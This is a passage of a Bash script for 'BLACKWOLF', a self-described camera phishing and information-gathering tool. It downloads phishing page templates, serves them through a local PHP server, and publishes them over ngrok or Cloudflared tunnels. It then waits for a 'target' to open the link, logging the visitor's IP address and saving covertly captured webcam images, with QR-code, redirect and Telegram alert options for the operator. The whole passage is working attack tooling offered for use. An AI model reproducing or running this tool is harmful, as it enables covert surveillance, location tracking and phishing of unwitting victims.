        if ! [ -d "$dire" ]; then
            echo -e "\n${error}Invalid directory!\n\007"
            sleep 1
        else
            export FOL="$dire"
            echo -e "\n${success}Directory changed successfully!\n"
            sleep 1
        fi
    elif echo $option | grep -q "p"; then
        printf "\n${ask}Enter Port:${cyan}\n\nBLACKWOLF${nc}@${blue}SOWNDHAR ${red}$ ${nc}"
        read newport
        if [[ "$newport" =~ ^[0-9]+$ ]]; then
            PORT="$newport"
            echo -e "\n${success}Port changed to ${PORT}!\n"
            sleep 1
        else
            echo -e "\n${error}Invalid port!\n\007"
            sleep 1
        fi
    elif echo $option | grep -q "t"; then
        if [ "$TN" == "Cloudflared" ]; then
            export TN="Ngrok"
        else
            export TN="Cloudflared"
        fi
    elif echo $option | grep -q "x"; then
        clear
        echo -e "$logo"
        echo -e "$red[ToolName]    ${cyan} :[BLACKWOLF]
$red[Version]     ${cyan} :[3.0]
$red[Description] ${cyan} :[Camera Phishing / Infogather tool]
$red[Author]      ${cyan} :[SOWNDHAR - Professional Hacker]
$red[Templates]   ${cyan} :[8]
$red[Based on]    ${cyan} :[HACK-CAMERA by X PHANTOM]"
printf "${cyan}\nBLACKWOLF${nc}@${cyan}SOWNDHAR ${red}$ ${nc}"
read about
    elif echo $option | grep -q "m"; then
        xdg-open "https://bit.ly/3PV3S3r" > /dev/null 2>&1 &
    elif echo $option | grep -q "0"; then
        exit 0
    else
        echo -e "\n${error}Invalid input!\007"
        sleep 1
    fi
done
cd "$cwd"
if [ -e websites.zip ];then
unzip websites.zip > /dev/null 2>&1
rm -rf websites.zip
fi
if ! [ -d "$dir" ];then
mkdir "$dir"
cd "$dir"
case "$dir" in
    qr|idcard|captcha|parcel) build_tpl "$dir" ;;
    *) netcheck
       wget -q --show-progress "https://github.com/XPH4N70M/files/raw/main/${dir}.zip"
       unzip "${dir}.zip" > /dev/null 2>&1
       rm -rf "${dir}.zip" ;;
esac
else
cd "$dir"
if ! [ -f "template.php" ]; then
    build_tpl "$dir"
fi
fi

# Hotspot required for termux
if $termux; then
echo -e "\n${info}If you haven't turned on hotspot, please enable it!"
sleep 3
fi
echo -e "\n${info}Starting PHP Server at 127.0.0.1:${PORT}\n"
netcheck
php -S 127.0.0.1:${PORT} > /dev/null 2>&1 &
sleep 2
echo -e "${info}Starting link tunnelers......\n"
if [ -e "$HOME/.cffolder/log.txt" ]; then
rm -rf "$HOME/.cffolder/log.txt"
fi
netcheck
cd "$HOME/.ngrokfolder" && ./ngrok http 127.0.0.1:${PORT} > /dev/null 2>&1 &
if $termux; then
cd "$HOME/.cffolder" && termux-chroot ./cloudflared tunnel -url "127.0.0.1:${PORT}" --logfile "log.txt" > /dev/null 2>&1 &
else
cd "$HOME/.cffolder" && ./cloudflared tunnel -url "127.0.0.1:${PORT}" --logfile "log.txt" > /dev/null 2>&1 &
fi
sleep 8
ngroklink=$(curl -s -N http://127.0.0.1:4040/api/tunnels | grep -o "https://[-0-9a-z]*\.ngrok.io")
if (echo "$ngroklink" | grep -q "ngrok"); then
ngrokcheck=true
else
ngrokcheck=false
fi
cflink=$(grep -o 'https://[-0-9a-z]*\.trycloudflare.com' "$HOME/.cffolder/log.txt")
if (echo "$cflink" | grep -q "cloudflare"); then
cfcheck=true
else
cfcheck=false
fi
link=""
while true; do
if ( $cfcheck && $ngrokcheck ); then
    if [ "$TN" == "Cloudflared" ]; then
        echo -e "${success}Cloudflared choosen!\n"
        link="$cflink"
        replacer "$link"
    else
        echo -e "${success}Ngrok choosen!\n"
        link="$ngroklink"
        replacer "$link"
    fi
    break
fi
if ( $cfcheck &&  ! $ngrokcheck ); then
    echo -e "${success}Cloudflared started succesfully!\n"
    link="$cflink"
    replacer "$link"
    break
fi
if ( ! $cfcheck && $ngrokcheck ); then
    echo -e "${success}Ngrok started succesfully!\n"
    link="$ngroklink"
    replacer "$link"
    break
fi
if ! ( $cfcheck && $ngrokcheck ); then
    echo -e "${error}Tunneling failed!\n"
    killer; exit 1
fi
done
sleep 1
status=$(curl -s --head -w %{http_code} 127.0.0.1:${PORT} -o /dev/null)
if echo "$status" | grep -q "404"; then
    echo -e "${error}PHP couldn't start!\n\007"
    killer; exit 1
else
    echo -e "${success}PHP started succesfully!\n"
fi
sleep 1
rm -rf ip.txt
echo -e "${info}Waiting for target. ${cyan}Press ${red}Ctrl + C ${cyan}to exit...\n"
echo -e "${cyan}Operator keys: ${red}q${cyan} QR  ${red}l${cyan} gallery  ${red}g${cyan} map  ${red}s${cyan} stats  ${red}n${cyan} telegram  ${red}c${cyan} redirect\n"
while true; do
    if read -t 1 -n 1 -s okey; then
        case "$okey" in
            q) if command -v qrencode > /dev/null 2>&1; then qrencode -t ANSIUTF8 "$link"; else echo -e "${error}qrencode not installed!\n"; fi ;;
            l) gallery ;;
            g) lastmap ;;
            s) stats ;;
            n) tgnotify ;;
            c) printf "\n${ask}Custom redirect URL:${cyan} "
               read curl_new
               if ! [ -z "$curl_new" ]; then
                   link="$curl_new"
                   replacer "$link"
               fi ;;
        esac
    fi
    if [[ -e "ip.txt" ]]; then
        echo -e "\007${success}Target opened the link!\n"
        while IFS= read -r line; do
            echo -e "${green}[${blue}*${green}]${yellow} $line"
        done < ip.txt
        echo ""
        cat ip.txt >> "$cwd/ips.txt"
        h=$(cat "$cwd/hits.count" 2>/dev/null); [ -z "$h" ] && h=0
        echo $((h+1)) > "$cwd/hits.count"
        rm -rf ip.txt
    fi
    sleep 0.5
    if [[ -e "log.txt" ]]; then
        echo -e "\007${success}IMAGE FILE RECEIVED ! Download...\n"
        file=`ls | grep png`
        mv -f $file "$FOL"
        rm -rf log.txt
        s=$(cat "$cwd/shots.count" 2>/dev/null); [ -z "$s" ] && s=0
        echo $((s+1)) > "$cwd/shots.count"
    fi
    sleep 0.5
done